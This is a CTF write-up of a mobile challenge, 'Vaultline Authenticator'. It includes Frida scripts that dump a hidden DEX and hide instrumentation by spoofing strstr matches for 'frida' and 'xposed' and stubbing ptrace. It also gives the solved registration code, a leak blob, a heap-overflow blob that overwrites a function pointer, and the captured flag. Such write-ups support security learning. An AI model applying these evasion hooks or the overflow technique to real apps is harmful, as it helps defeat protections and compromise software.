---
id: "0xv01d-vaultline-authenticator"
title: "Vaultline Authenticator"
category: "CTF Writeups"
competition: "0xV01D CTF Qualifiers 2026"
competitionLogo: "/media/0xv01d-2026/logo.webp"
date: "2027-01-01"
summary: "First blood. A hidden app, a code checked by a custom VM, then a leak and a heap overflow to call a function the app never calls."
flag: "0xVO1D{unp4ck_th3_vm_th3n_sm4sh_th3_h4ndl3r}"
series: "0xv01d-2026"
seriesRole: "challenge"
track: "mobile"
order: 1
tags:
  - "Mobile Security"
  - "Reverse Engineering"
  - "Binary Exploitation"
---

```challenge
title: Vaultline Authenticator
category: Mobile
author: 0xSpogne
solves: 94
blood: MOJO-JOJO

"Vaultline Authenticator" is an enterprise 2FA app. When you unpack it, the real app is nowhere to be found: the visible DEX is only a shim that loads the real payload from `assets/vl/core.bin` into memory.

Inside: anti-analysis protections, a custom-opcode VM guarding the registration code, and a "recovery bundle" importer containing a heap overflow that lets you overwrite a function pointer.

The flag is double-wrapped inside `libshell.so`, and its inner key is the registration code itself, which is not stored in the package and must be solved.
```

I got first blood on this one, and there's a story behind it.

![First blood on Vaultline Authenticator](/media/0xv01d-2026/first-blood-vaultline.webp)

## The broken attachment

For the whole first day, the attachment was wrong. The last piece was missing: the encrypted flag and
the function that decrypts it weren't in the APK at all. The app didn't even start properly:

| | |
|:--:|:--:|
| ![Day one, the broken version](/media/0xv01d-2026/vaultline-blocked.webp) | ![The fixed version](/media/0xv01d-2026/vaultline-tokens.webp) |

I didn't know anything was missing, so I kept going. By the end of the day I had the full chain: the hidden app, the
registration code, the leak and the overflow. I could make the app jump to any address I wanted, but
there was nowhere useful to jump.

I went through the native library again and again thinking I had missed something. I hadn't. That's
when I knew that once the attachment was fixed, it would be a matter of minutes.

The fixed APK came the next night. I downloaded it at 00:10, and first blood was at 00:13.

I really like this challenge and the idea behind it. It mixes mobile reverse engineering with
understanding memory, and even some binary exploitation. You can do a lot of it statically, but I went
the dynamic way, with Frida.

## An app with no app

Open the APK in jadx and the manifest lists three screens:

```text
com.vaultline.core.TokenActivity
com.vaultline.core.EnrolActivity
com.vaultline.core.RecoveryActivity
```

But there's no `core` package in the code. What you have is a small class called `Shell`. It decrypts
`assets/vl/core.bin` and loads the result with `InMemoryDexClassLoader`, so the real app never touches
the disk.

The app has to decrypt it to run, so let it do the work. Hook the class loader and save what it gets:

```js
const L = Java.use("dalvik.system.InMemoryDexClassLoader");
const FOS = Java.use("java.io.FileOutputStream");
const ctor = L.$init.overload("java.nio.ByteBuffer", "java.lang.ClassLoader");

ctor.implementation = function (buf, parent) {
  const fos = FOS.$new("/data/data/com.vaultline.authenticator/core.dex");
  fos.getChannel().write(buf.asReadOnlyBuffer());
  fos.close();
  return ctor.call(this, buf, parent);
};
```

Nothing was dumped. The log says why:

```text
vaultline.core: refusing unwrap, guard 18
```

## Getting past the guard

The app reads its own memory map and looks for words like `frida`, `gadget` and `xposed`. If it finds
one, it writes 18 in a variable called the guard, then refuses to decrypt anything. It also calls
`ptrace` on itself, which can freeze it under Frida.

All the searches go through `strstr`, so I make it answer "not found" for those words, and `ptrace`
does nothing:

```js
const libc = n => Module.getExportByName("libc.so", n);
const BAD = ["frida", "gadget", "gum-js-loop", "linjector",
  "re.frida", "xposed", "substrate", "TracerPid:"];

Interceptor.attach(libc("strstr"), {
  onEnter(a) { this.hide = BAD.includes(a[1].readCString()); },
  onLeave(r) { if (this.hide) r.replace(ptr(0)); }
});
Interceptor.replace(libc("ptrace"),
  new NativeCallback(() => 0, "long", ["int", "int", "pointer", "pointer"]));
```

Now the dump works, and we can read the three hidden screens. One shows the 2FA codes, one asks for a
16-character enrolment code, and one imports a "recovery blob" in hex. The import is locked until you
enrol.

## The registration code

The code is checked in `libshell.so`, by a small VM with its own instructions: 871 bytes of bytecode,
8 registers, and basic operations like load, XOR, multiply and jump.

This is the one part where running the app doesn't help much, because it only tells you right or
wrong. So I wrote a small disassembler for it.

It looks scary, but it does something simple. It splits the 16 characters into 4 groups of 4, and for
each group:

```text
x = seed
for each character c:
    x = (x ^ c) * constant
x must equal the target
```

The groups don't depend on each other, so you solve 4 characters at a time instead of 16. Each group
has only one answer:

```text
VL7KQ3M9ZX2TB4NP
```

![The code is accepted](/media/0xv01d-2026/vaultline-enrolled.webp)

Keep this code, it's used twice. It opens the import screen, and it's also part of the key for the flag.

## The bug

The screen itself tells you the format of a recovery blob:

```text
"VLRB" | version (2 bytes) | kind (2 bytes) | record length (4 bytes) | record
```

When you import one, the library puts your record in an object on the heap:

```text
+------------------------+---------------------+
| record, 64 bytes       | pointer to handler  |
+------------------------+---------------------+
```

It copies as many bytes as the blob says, and never checks that it fits in 64. Then it calls the
handler. So with 72 bytes, the last 8 replace the pointer, and the app jumps wherever I want.

I got the bug pretty fast. What I didn't get at first was where to jump, because the library is loaded
at a different address every time.

## The leak

That's what the other kind of blob is for. A blob of kind 2 with an empty record:

```text
564c52420500020000000000
```

makes the app print its own state on the screen, with the handler's address in it:

![The handler's address, leaked on the screen](/media/0xv01d-2026/vaultline-leak.webp)

One real address is enough. The library moves as one block, so the distance between two functions
never changes.

## The missing piece

On the first day this is where I was stuck. In the fixed version there's a new function at `0x24b0`,
and nothing in the app calls it. It takes the code you enrolled with, decrypts 44 bytes, and writes
them to the log.

The normal handler is at `0x2820`, so on x86_64:

```text
target = leaked handler - 0x370
```

On arm64 the distance is `0x2ec`.

## All together

Everything has to happen in the same run, because the code is only kept in memory and the addresses
change at every start:

1. Enrol with the code.
2. Import the kind 2 blob and read the address.
3. Subtract `0x370`.
4. Import a kind 1 blob: 64 `A`s, then the new address in little endian.

I put it all in one Frida script that uses the app's real screens. When the app
starts under Frida, Android doesn't find those screens, so the script also loads them from the hidden dex:

```bash
frida -U -f com.vaultline.authenticator -l solve.js
```

![The overflow blob, imported](/media/0xv01d-2026/vaultline-overflow.webp)

The screen only says `import complete`. The flag is in the log:

```text
[1] Enrol with VL7KQ3M9ZX2TB4NP
    [app log] tenant enrolment accepted

[2] Leak blob: 564c52420500020000000000
    [app log] handler=0x738f66744820 guard=0 enrolled=1 protocol=vaultline-core-v5

[3] Leaked handler 0x738f66744820  ->  hidden function 0x738f667444b0

[4] Overflow blob: 564c5242050001004800000041414141...b04474668f730000
    [app log] recovery payload issued: 0xVO1D{unp4ck_th3_vm_th3n_sm4sh_th3_h4ndl3r}
```

The flag is wrapped in two XOR layers. The first key is the SHA-256 of the VM's bytecode, and the
second is the SHA-256 of the registration code. So you can also undo both in a few lines of Python and
get the same flag.

## gg

gg to 0xSpogne. Every step gives you something you need for the next one, and the flag is basically
the summary of the challenge.
